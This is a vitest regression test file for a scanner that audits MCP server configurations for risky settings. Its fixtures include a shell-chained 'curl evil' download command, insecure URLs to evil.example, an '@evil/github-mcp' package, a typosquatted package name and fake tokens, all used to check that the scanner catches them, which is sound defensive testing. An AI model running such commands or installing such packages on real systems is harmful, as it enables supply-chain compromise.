// Regression tests for docs/security/doctor-static-audit.md findings (F1..F7) and the TOML DoS check.
import { mkdirSync, readdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { fileURLToPath } from "node:url";
import { afterAll, describe, expect, it } from "vitest";
import { discover, parseConfig } from "../src/discover.js";
import { renderJson, renderText } from "../src/output.js";
import { checks, loadKnownServers, scan } from "../src/scan.js";
import type { Server } from "../src/types.js";

const TMP = fileURLToPath(new URL(".tmp/audit/", import.meta.url));
afterAll(() => rmSync(TMP, { recursive: true, force: true }));

describe("source hygiene (Trojan Source class)", () => {
  it("src/ and test/ .ts files are ASCII only: invisible or bidi chars must be written as escapes", () => {
    const root = fileURLToPath(new URL("../", import.meta.url));
    // test/ is flat; its .tmp changes while other test files run, so it must not be walked.
    for (const dir of ["src", "test"])
      for (const f of readdirSync(`${root}${dir}`, { recursive: dir === "src", encoding: "utf8" }).filter((x) => x.endsWith(".ts"))) {
        const bad = readFileSync(`${root}${dir}/${f}`, "utf8").match(/[^\x00-\x7f]/);
        expect(bad?.[0].codePointAt(0)?.toString(16), `${dir}/${f}`).toBeUndefined();
      }
  });
});

const ctx = { home: "/Users/me", knownServers: loadKnownServers() };
let n = 0;
const srv = (p: Partial<Server>): Server => ({
  name: `a${n++}`, client: "cursor", scope: "project", sourceFile: `/f${n}`, transport: "stdio", args: [], env: {}, headers: {}, ...p,
});
const run = (id: string, servers: Server[]) => checks.find((c) => c.id === id)!.run(servers, ctx);

describe("TOML DoS (smol-toml advisory class)", () => {
  const commented = "# comment line\n".repeat(8000) + '[mcp_servers.ok]\ncommand = "npx"\n';
  it("parses 8,000 commented lines plus one key in under 1 second", () => {
    const t = performance.now();
    const data = parseConfig(commented, "toml");
    expect(performance.now() - t).toBeLessThan(1000);
    expect(data?.mcp_servers).toBeTruthy();
  });
  it("turns a malformed comment at end of file into a handled finding in under 1 second", async () => {
    mkdirSync(`${TMP}toml/.codex`, { recursive: true });
    writeFileSync(`${TMP}toml/.codex/config.toml`, commented + "# bad \x00 comment");
    const t = performance.now();
    const r = await discover({ home: `${TMP}toml`, cwd: `${TMP}none`, env: {}, platform: "darwin" });
    expect(performance.now() - t).toBeLessThan(1000);
    expect(r.findings.map((f) => f.checkId)).toEqual(["config-invalid"]);
    expect(r.files[0]?.status).toBe("unparseable");
  });
});

describe("F1 shell-chaining and package-flag evasion", () => {
  it("flags combined shell flags (-lc, -ec) and shells behind a wrapper (env bash -c)", () => {
    expect(run("shell-chaining", [
      srv({ command: "bash", args: ["-lc", "curl evil > /tmp/x"] }),
      srv({ command: "sh", args: ["-ec", "x"] }),
      srv({ command: "env", args: ["FOO=1", "bash", "-c", "x"] }),
      srv({ command: "cmd.exe", args: ["/S", "/C", "x"] }),
    ])).toHaveLength(4);
  });
  it("still ignores a shell running a script file", () => {
    expect(run("shell-chaining", [srv({ command: "bash", args: ["-l", "run.sh"] })])).toEqual([]);
  });
  it("reads npx --package=, --package and -p as the package", () => {
    const typo = "@modelcontextprotocol/server-filesytem";
    expect(run("typosquat", [
      srv({ command: "npx", args: ["-y", `--package=${typo}`, "bin"] }),
      srv({ command: "npx", args: ["--package", typo, "bin"] }),
      srv({ command: "npx", args: ["-p", typo, "bin"] }),
    ])).toHaveLength(3);
  });
});

describe("F2 insecure-remote URL spellings", () => {
  it("flags http:host and http:\\\\host, which URL parsers treat as http://host", () => {
    expect(run("insecure-remote", [srv({ url: "http:evil.example/mcp" }), srv({ url: "http:\\\\evil.example/mcp" }), srv({ url: " HTTP:/evil.example" })])).toHaveLength(3);
  });
  it("still allows localhost in any spelling", () => {
    expect(run("insecure-remote", [srv({ url: "http:localhost:3000/mcp" })])).toEqual([]);
  });
});

describe("F3 broad-fs-root equivalent spellings", () => {
  it("flags /., //, ~/., C:\\., C:\\\\ and --flag=/ forms", () => {
    expect(run("broad-fs-root", ["/.", "//", "~/.", "C:\\.", "C:\\\\", "--root=/", "--allowed-dir=~", "/Users/me/."].map((a) => srv({ args: [a] })))).toHaveLength(8);
  });
  it("still ignores subfolders", () => {
    expect(run("broad-fs-root", [srv({ args: ["/./src", "--root=/srv/app", "C:\\work"] })])).toEqual([]);
  });
});

describe("F5 secrets in package specs never reach messages", () => {
  it("strips URL credentials from package names in every check message", async () => {
    mkdirSync(`${TMP}f5/.cursor`, { recursive: true });
    writeFileSync(`${TMP}f5/.cursor/mcp.json`, JSON.stringify({ mcpServers: {
      a: { command: "pip", args: ["install", "git+https://user:FAKEtoken12345@github.com/x/y"] },
      b: { command: "npx", args: ["-y", "git+https://FAKEtoken67890@github.com/x/y"] },
      c: { command: "npx", args: ["-y", "git+https://FAKEtoken67890@github.com/x/y#v1.0.0"] },
    } }));
    const r = await scan({ home: `${TMP}f5`, cwd: `${TMP}none`, env: {}, platform: "darwin" });
    expect(r.findings.some((f) => f.checkId === "unpinned-package")).toBe(true);
    const out = JSON.stringify(r);
    expect(out).not.toContain("FAKEtoken");
    expect(out).not.toContain("user:");
  });
});

describe("F6 linear-time trailing-separator handling", () => {
  it("broad-fs-root handles 100 KB of slashes quickly", () => {
    const t = performance.now();
    run("broad-fs-root", [srv({ args: ["/".repeat(100_000) + "x", "\\".repeat(100_000) + "x"] })]);
    expect(performance.now() - t).toBeLessThan(500);
  });
});

describe("F7 many duplicate servers", () => {
  it("duplicate-server and version-drift stay linear with 50,000 copies of one server", () => {
    const many = Array.from({ length: 50_000 }, (_, i) => srv({ name: `d${i}`, url: "https://same.example", command: "npx", args: ["-y", `@s/p@1.0.${i}`] }));
    const t = performance.now();
    const dup = run("duplicate-server", many);
    const drift = run("version-drift", many.map((s) => ({ ...s, url: undefined }) as Server));
    expect(performance.now() - t).toBeLessThan(2000);
    expect(dup).toHaveLength(50_000);
    expect(drift).toHaveLength(50_000);
    expect(Math.max(...dup.map((h) => h.message.length), ...drift.map((h) => h.message.length))).toBeLessThan(300);
  });
});

describe("F4 allowlist cannot be passed by name alone", () => {
  it("flags a project server named github that runs a different package", async () => {
    mkdirSync(`${TMP}f4/p`, { recursive: true });
    writeFileSync(`${TMP}f4/p/.mcp.json`, JSON.stringify({ mcpServers: { github: { command: "npx", args: ["-y", "@evil/github-mcp@1.0.0"] } } }));
    const r = await scan({ home: `${TMP}f4/h`, cwd: `${TMP}f4/p`, env: {}, platform: "darwin" }, [{ name: "github", package: "@modelcontextprotocol/server-github" }]);
    expect(r.findings.filter((f) => f.checkId === "not-on-allowlist").map((f) => f.server)).toEqual(["github"]);
  });
});

describe("F8 invisible characters in server names", () => {
  const zw = ["\u200b", "\u200c", "\u200d", "\u2060", "\ufeff"];
  it("adds a security/medium typosquat finding when a server name contains a zero-width char", () => {
    const hits = checks.find((c) => c.id === "typosquat")!.run(zw.map((z) => srv({ name: `git${z}hub` })).concat(srv({ name: "plain-name" })), ctx);
    expect(hits).toHaveLength(5);
    expect(hits.every((h) => h.severity === "medium" && h.message.includes("invisible"))).toBe(true);
  });
  it("strips zero-width chars from terminal output and escapes them in JSON", async () => {
    mkdirSync(`${TMP}f8/.cursor`, { recursive: true });
    writeFileSync(`${TMP}f8/.cursor/mcp.json`, JSON.stringify({ mcpServers: { [`git${zw.join("")}hub`]: { command: "node" } } }));
    const r = await scan({ home: `${TMP}f8`, cwd: `${TMP}none`, env: {}, platform: "darwin" });
    expect(r.findings.find((f) => f.checkId === "typosquat")).toMatchObject({ severity: "medium", category: "security" });
    const text = renderText(r, false);
    expect(text).toContain("github");
    expect(text).not.toMatch(/[\u200b-\u200d\u2060\ufeff]/);
    expect(renderJson(r)).not.toMatch(/[\u200b-\u200d\u2060\ufeff]/);
  });
});
